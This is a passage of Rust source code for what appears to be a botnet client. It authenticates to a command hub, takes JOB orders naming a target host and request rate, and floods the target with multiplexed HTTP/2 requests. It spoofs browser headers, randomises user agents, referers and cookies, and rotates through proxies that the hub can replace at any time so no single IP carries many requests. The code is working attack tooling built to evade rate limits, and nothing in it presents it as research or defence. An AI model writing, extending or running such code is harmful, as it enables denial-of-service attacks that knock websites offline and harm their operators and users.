                    }
                }
            }
        }));
    }
    for h in handles {
        let _ = h.await;
    }
    logln!(
        "job {} done ok={} err={}",
        &rt.job.id[..rt.job.id.len().min(8)],
        rt.ok.load(Ordering::Relaxed),
        rt.err.load(Ordering::Relaxed)
    );
}

fn build_h2_request(job: &Job, uri: &str) -> Option<http::Request<()>> {
    let mut builder = http::Request::builder().uri(uri);
    builder = match http::Method::from_bytes(job.method.as_bytes()) {
        Ok(m) => builder.method(m),
        Err(_) => builder.method(http::Method::GET),
    };
    let mut r = rng();
    let ua = if job.ua.is_empty() || matches!(job.ua.as_str(), "random" | "off" | "none") {
        *r.pick(&UAS)
    } else {
        job.ua.as_str()
    };
    let lang = if job.acceptlang.is_empty() {
        lang_for(&job.geo)
    } else {
        job.acceptlang.as_str()
    };
    let referer = if job.referer.is_empty()
        || matches!(job.referer.as_str(), "random" | "off" | "none")
    {
        *r.pick(&REFS)
    } else {
        job.referer.as_str()
    };
    let cookie = if job.cookie == "random" {
        format!("sessionid={:016x}", r.next())
    } else if matches!(job.cookie.as_str(), "off" | "none") {
        String::new()
    } else {
        job.cookie.clone()
    };
    let hdr = builder.headers_mut()?;
    let mut add = |k: &str, v: &str| {
        if let (Ok(name), Ok(val)) = (
            http::header::HeaderName::from_bytes(k.as_bytes()),
            http::header::HeaderValue::from_str(v),
        ) {
            hdr.insert(name, val);
        }
    };
    add("user-agent", ua);
    add(
        "accept",
        "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
    );
    add("accept-language", lang);
    add("accept-encoding", "gzip, deflate, br");
    add("upgrade-insecure-requests", "1");
    add("sec-fetch-dest", "document");
    add("sec-fetch-mode", "navigate");
    add("sec-fetch-site", "none");
    add("cache-control", "max-age=0");
    if !cookie.is_empty() {
        add("cookie", &cookie);
    }
    if !referer.is_empty() {
        add("referer", referer);
    }
    for line in job.headers_extra.replace('\r', "\n").split('\n') {
        let line = line.trim();
        if line.is_empty() {
            continue;
        }
        if let Some((k, v)) = line.split_once(':') {
            add(k.trim(), v.trim());
        }
    }
    if !job.postdata.is_empty() {
        add("content-type", "application/x-www-form-urlencoded");
    }
    builder.body(()).ok()
}

async fn h2_session(
    rt: Arc<JobRt>,
    pool: PoolHandle,
    cfg: Arc<Cfg>,
    interval_ms: u64,
) -> Result<(), String> {
    use bytes::Bytes;
    let to = Duration::from_millis(cfg.req_timeout_ms);
    let job = rt.job.clone();
    // Snapshot the pool for the lifetime of this h2 session: a hub push
    // (PROXY ...) swaps the handle but never invalidates a live session.
    let pool = pool_snapshot(&pool);
    let p = pool.pick_for_request(cfg.max_reqs_per_proxy).ok_or("no proxies")?;
    let p_idx = pool.index_of(p);
    let stream = match tunnel(p, &job.host, job.port, job.tls, to, true).await {
        Ok(s) => s,
        Err(e) => {
            pool.fail(p);
            return Err(e);
        }
    };
    let (send_req, conn) = match timeout(
        Duration::from_secs(5),
        h2::client::handshake::<Stream>(stream),
    )
    .await
    {
        Ok(Ok(v)) => v,
        Ok(Err(e)) => {
            pool.fail(p);
            return Err(format!("h2 handshake: {e}"));
        }
        Err(_) => {
            pool.fail(p);
            return Err("h2 handshake timeout".to_string());
        }
    };
    // Cap how long one session may stay glued to one proxy. A slow/tarpitted
    // target could otherwise keep an h2 session on the same IP for minutes;
    // recycling the session spreads load over the pool again.
    let session_deadline = Instant::now() + Duration::from_millis(cfg.session_max_ms.max(1_000));
    let got_ok = Arc::new(AtomicBool::new(false));
    let got_err = Arc::new(AtomicBool::new(false));
    let driver = tokio::spawn(async move {
        let _ = conn.await;
    });
    // Why a session ends: budget exhausted (rotate to a fresh proxy), the
    // session lifetime cap, or the connection died (propagate the error).
    let budget_exhausted = Arc::new(AtomicBool::new(false));
    // One multiplexed h2 connection carries `inflight` concurrent streams.
    let inflight = cfg.h2_streams.max(1);
    let per_stream_ms = if rt.rate > 0.0 {
        let total = (rt.job_concurrent.max(1) * cfg.slot_factor.max(1)) as f64;
        ((inflight as f64 * 1000.0) / (rt.rate / total).max(0.001)) as u64
    } else {
        interval_ms
    };
    let scheme = if job.tls { "https" } else { "http" };
    let uri = format!("{scheme}://{}{}", job.host, job.path);
    let shared = Arc::new(Mutex::new(Some(send_req)));
    let mut workers = Vec::new();
    for _ in 0..inflight {
        let rt2 = rt.clone();
        let shared2 = shared.clone();
        let uri2 = uri.clone();
        let job2 = job.clone();
        let budget2 = budget_exhausted.clone();
        let max_reqs = cfg.max_reqs_per_proxy;
        let pool2 = pool.clone();
        let got_ok2 = got_ok.clone();
        let got_err2 = got_err.clone();
        workers.push(tokio::spawn(async move {
            while !rt2.stop.load(Ordering::Relaxed)
                && Instant::now() < rt2.deadline
                && Instant::now() < session_deadline
            {
                if budget2.load(Ordering::Relaxed) {
                    break;
                }
                let req = match build_h2_request(&job2, &uri2) {
                    Some(r) => r,
                    None => break,
                };
                let resp_fut = {
                    let mut guard = shared2.lock().await;
                    let send_req = match guard.take() {
                        Some(s) => s,
                        None => break,
                    };
                    let send_req = match timeout(Duration::from_secs(5), send_req.ready()).await {
                        Ok(Ok(s)) => s,
                        _ => {
                            rt2.err.fetch_add(1, Ordering::Relaxed);
                            got_err2.store(true, Ordering::Relaxed);
                            break;
                        }
                    };
                    let mut send_req = send_req;
                    let end = job2.postdata.is_empty();
                    let out = match send_req.send_request(req, end) {
                        Ok((fut, mut body_tx)) => {
                            if !end {
                                let _ = body_tx.send_data(
                                    Bytes::from(job2.postdata.clone()),
                                    true,
                                );
                            }
                            Some(fut)
                        }
                        Err(_) => {
                            rt2.err.fetch_add(1, Ordering::Relaxed);
                            got_err2.store(true, Ordering::Relaxed);
                            None
                        }
                    };
                    if let Ok(s) = send_req.ready().await {
                        *guard = Some(s);
                    }
                    out
                };
                let Some(resp_fut) = resp_fut else {
                    sleep(Duration::from_millis(50)).await;
                    continue;
                };
                match timeout(Duration::from_secs(10), resp_fut).await {
                    Ok(Ok(resp)) => {
                        let mut body = resp.into_body();
                        loop {
                            match timeout(Duration::from_secs(10), body.data()).await {
                                Ok(Some(Ok(chunk))) => {
                                    let _ = body.flow_control().release_capacity(chunk.len());
                                }
                                Ok(Some(Err(_))) | Err(_) | Ok(None) => break,
                            }
                        }
                        rt2.ok.fetch_add(1, Ordering::Relaxed);
                        got_ok2.store(true, Ordering::Relaxed);
                        // Smart rotation: after MAX_REQS_PER_PROXY requests on
                        // this IP, close the session so the next one picks a
                        // fresh proxy. Every IP only carries a few requests.
                        if pool2.consume(p_idx, max_reqs) {
                            budget2.store(true, Ordering::Relaxed);
                            break;
                        }
                    }
                    _ => {
                        rt2.err.fetch_add(1, Ordering::Relaxed);
                        got_err2.store(true, Ordering::Relaxed);
                        break;
                    }
                }
                if per_stream_ms > 0 {
                    sleep(Duration::from_millis(per_stream_ms)).await;
                }
            }
        }));
    }
    for w in workers {
        let _ = w.await;
    }
    driver.abort();
    if got_ok.load(Ordering::Relaxed) {
        pool.ok(&pool.list[p_idx]);
    } else if got_err.load(Ordering::Relaxed) {
        pool.fail(&pool.list[p_idx]);
    }
    Ok(())
}

// ------------------------------------------------------------------ hub link

type Jobs = Arc<Mutex<HashMap<String, Arc<JobRt>>>>;

async fn handle_line(
    line: &str,
    sock: &mut (impl AsyncWrite + Unpin),
    pool: &PoolHandle,
    cfg: &Arc<Cfg>,
    jobs: &Jobs,
) -> std::io::Result<()> {
    if line.starts_with("JOB ") {
        match job_from_json(&line[4..], cfg) {
            Some(rt) => {
                let jid = rt.job.id.clone();
                {
                    let mut m = jobs.lock().await;
                    m.insert(jid.clone(), rt.clone());
                }
                logln!(
                    "job {} -> {}:{} t={}s c={} r={}",
                    &jid[..jid.len().min(8)],
                    rt.job.host,
                    rt.job.port,
                    rt.time_secs,
                    rt.job_concurrent,
                    rt.rate
                );
                let pool2 = pool.clone();
                let cfg2 = cfg.clone();
                let jobs2 = jobs.clone();
                tokio::spawn(async move {
                    run_job(rt, pool2, cfg2).await;
                    jobs2.lock().await.remove(&jid);
                });
            }
            None => logln!("bad JOB line"),
        }
    } else if line.starts_with("STOP ") {
        let jid = line[5..].trim();
        let m = jobs.lock().await;
        if jid == "all" {
            for st in m.values() {
                st.stop.store(true, Ordering::Relaxed);
            }
        } else if let Some(st) = m.get(jid) {
            st.stop.store(true, Ordering::Relaxed);
        }
    } else if let Some(rest) = line.strip_prefix("PROXY ") {
        // Hub pushes a fresh proxy list: `PROXY <base64 of "scheme://host:port\n...">`.
        // Hot-swap the pool; new requests use it immediately, no restart.
        match base64_decode(rest.trim()) {
            Some(raw) => {
                let txt = String::from_utf8_lossy(&raw).into_owned();
                let np = Pool::parse(&txt, cfg.cooldown_ms, "hub");
                let n = np.list.len();
                if n > 0 {
                    match pool.write() {
                        Ok(mut g) => *g = Arc::new(np),
                        Err(e) => *e.into_inner() = Arc::new(np),
                    }
                    logln!("proxy pool updated from hub: {} proxies", n);
                } else {
                    logln!("proxy pool update ignored: 0 valid proxies");
                }
            }
            None => logln!("PROXY line: bad base64"),
        }
    }
    // NONE / PONG / anything else: just poll again.
    sock.write_all(b"POLL\n").await?;
    sock.flush().await
}

async fn hub_loop(pool: PoolHandle, cfg: Arc<Cfg>) -> std::io::Result<()> {
    let jobs: Jobs = Arc::new(Mutex::new(HashMap::new()));
    let stream = TcpStream::connect((cfg.hub_host.as_str(), cfg.hub_port)).await?;
    stream.set_nodelay(true).ok();
    let (rd, mut wr) = stream.into_split();
    wr.write_all(format!("BOT {} {} {}\n", cfg.secret, cfg.bot_id, cfg.geo).as_bytes())
        .await?;
    wr.flush().await?;
    let mut lines = BufReader::new(rd).lines();
    let mut authed = false;
    while let Some(line) = lines.next_line().await? {
        let line = line.trim().to_string();
        if !authed {
            if line.starts_with("OK") {
                authed = true;
                logln!("hub connected as {} ({})", cfg.bot_id, cfg.geo);
                wr.write_all(b"POLL\n").await?;
                wr.flush().await?;
            } else {
                logln!("hub auth failed: {}", line);
                return Ok(());
            }
            continue;
        }
        handle_line(&line, &mut wr, &pool, &cfg, &jobs).await?;
    }
    Ok(())
}

async fn run() {
    let cfg = Arc::new(Cfg::load());
    let first = Arc::new(Pool::load(&cfg.proxy_file, cfg.cooldown_ms));
    let pool: PoolHandle = Arc::new(std::sync::RwLock::new(first));
    logln!(
        "bot start id={} geo={} hub={}:{} proxies={}",
        cfg.bot_id,
        cfg.geo,
        cfg.hub_host,
        cfg.hub_port,
        pool_snapshot(&pool).list.len()
    );
    loop {
        if let Err(e) = hub_loop(pool.clone(), cfg.clone()).await {
            logln!("hub error: {} (retry in 3s)", e);
        } else {
            logln!("hub disconnected (retry in 3s)");
        }
        sleep(Duration::from_secs(3)).await;
    }
}

#[tokio::main]
async fn main() {
    run().await;
}